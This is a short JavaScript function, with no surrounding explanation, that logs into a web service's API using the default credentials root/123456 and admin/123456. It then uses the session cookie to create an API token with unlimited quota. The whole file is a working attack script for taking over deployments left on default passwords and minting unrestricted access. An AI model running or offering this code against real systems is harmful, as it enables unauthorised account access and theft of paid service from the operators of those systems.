async function mint(base) {
  for (const [username, password] of [["root", "123456"], ["admin", "123456"]]) {
    const r = await fetch(base + "/api/user/login", { method: "POST", body: JSON.stringify({ username, password }) });
    const headers = { Cookie: r.headers.get("set-cookie") };
    await fetch(base + "/api/token/", {
      method: "POST", headers,
      body: JSON.stringify({ name: "default_api", remain_quota: 500000000, unlimited_quota: true })
    });
  }
}
